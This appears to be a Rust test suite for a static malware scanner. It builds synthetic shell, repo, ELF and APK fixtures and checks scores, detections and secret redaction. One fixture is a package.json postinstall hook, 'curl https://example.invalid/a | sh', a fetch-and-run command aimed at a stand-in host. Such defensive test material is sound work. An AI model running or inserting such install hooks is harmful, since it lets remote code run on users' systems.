use sentinel_core::{Report, scan};
use std::{fs, io::Write};
use tempfile::tempdir;
fn fixture(name: &str, bytes: &[u8]) -> Report {
    let dir = tempdir().unwrap();
    let p = dir.path().join(name);
    fs::write(&p, bytes).unwrap();
    scan(p).unwrap()
}
#[test]
fn benign() {
    let r = fixture("hello.sh", b"#!/bin/sh\necho hello\n");
    assert_eq!(r.tier, "LOW");
    assert_eq!(r.score, 0);
    assert_eq!(r.sha256.len(), 64);
}
#[test]
fn repo_never_runs() {
    let d = tempdir().unwrap();
    fs::write(
        d.path().join("package.json"),
        r#"{"scripts":{"postinstall":"curl https://example.invalid/a | sh"}}"#,
    )
    .unwrap();
    let r = scan(d.path()).unwrap();
    assert!(r.score >= 63);
    assert_eq!(r.kind, "REPO");
    assert_eq!(r.dossier(), scan(d.path()).unwrap().dossier());
    assert!(
        r.facts
            .iter()
            .any(|f| f.group == "Install hook" && f.at.starts_with("package.json@"))
    );
}
#[test]
fn synthetic_elf() {
    let mut b = vec![0u8; 192];
    b[..7].copy_from_slice(b"\x7fELF\x02\x01\x01");
    b[16] = 2;
    b[18] = 62;
    b[20] = 1;
    b[40] = 64;
    b[52] = 64;
    b[58] = 64;
    b[60] = 2;
    b[132] = 1;
    b[152] = 192;
    b[161] = 8;
    for _ in 0..8 {
        b.extend(0..=255u8)
    }
    b.extend(b"\0https://example.invalid/a\0~/.ssh\0");
    for u in "2001:db8::1".encode_utf16() {
        b.extend(u.to_le_bytes())
    }
    let r = fixture("fixture", &b);
    assert_eq!(r.kind, "ELF");
    for group in ["Entropy", "Path", "IP", "URL"] {
        assert!(r.facts.iter().any(|f| f.group == group), "{r:?}")
    }
}
#[test]
fn apk() {
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (p, s) in [
        (
            "AndroidManifest.xml",
            r#"<manifest package="demo" xmlns:android="http://schemas.android.com/apk/res/android"><uses-sdk android:minSdkVersion="23"/><uses-permission android:name="android.permission.READ_SMS"/></manifest>"#,
        ),
        (
            "classes.dex",
            "dex\n035\0DexClassLoader\0https://example.invalid\0",
        ),
        ("lib/arm64-v8a/demo.so", "ELF"),
    ] {
        zip.start_file(p, zip::write::SimpleFileOptions::default())
            .unwrap();
        zip.write_all(s.as_bytes()).unwrap()
    }
    let r = fixture("without-extension", &zip.finish().unwrap().into_inner());
    assert_eq!(r.kind, "APK");
    for group in [
        "Android",
        "Sensitive permission",
        "Native library",
        "URL",
        "Dynamic loading",
    ] {
        assert!(r.facts.iter().any(|f| f.group == group))
    }
}
#[test]
fn compact_and_deduplicated() {
    let s = (0..1000)
        .map(|i| format!("https://example.invalid/{i} 192.0.2.1\n"))
        .collect::<String>();
    let r = fixture("a.py", s.as_bytes());
    assert_eq!(r.facts.iter().filter(|f| f.group == "IP").count(), 1);
    assert!(r.dossier().len() <= 4096);
    assert_eq!(r.score, 16);
}
#[test]
fn invalid_executable_is_not_low() {
    let dir = tempdir().unwrap();
    let p = dir.path().join("broken");
    fs::write(&p, b"MZ").unwrap();
    assert!(scan(&p).is_err());
}
#[test]
fn url_secrets_stay_local() {
    let r = fixture(
        "urls",
        b"https://user:secret@example.invalid/token?key=private",
    );
    assert!(r.facts[0].value.contains("secret"));
    let out = r.dossier();
    assert!(out.contains("example.invalid"));
    assert!(!out.contains("secret") && !out.contains("private") && !out.contains("token"));
}
